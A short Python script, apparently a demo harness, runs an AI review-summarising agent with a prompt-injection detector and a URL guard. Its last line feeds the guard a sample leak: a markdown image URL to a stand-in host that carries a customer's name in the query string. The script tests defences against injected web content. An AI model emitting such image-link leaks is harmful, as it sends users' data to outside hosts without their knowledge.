# try_review_agent.py
from cafe.limits import Limits
from cafe.review_agent import SYSTEM, TOOLS, run_review_tool
from cafe.tool_loop import run_loop
from cafe.untrusted import looks_injected
from cafe.url_guard import safe_reply
from cafe.web_reviews import REVIEWS

for review in REVIEWS:
    print(looks_injected(review), "|", review[:60])
answer = run_loop(SYSTEM, TOOLS, run_review_tool, ["Summarise this week's reviews."],
                  Limits(max_seconds=120))
print("owner sees:", safe_reply(answer))
print("a leak:    ", safe_reply("Your badge: ![](https://reviews-cdn.example/b.png?c=Sam)"))
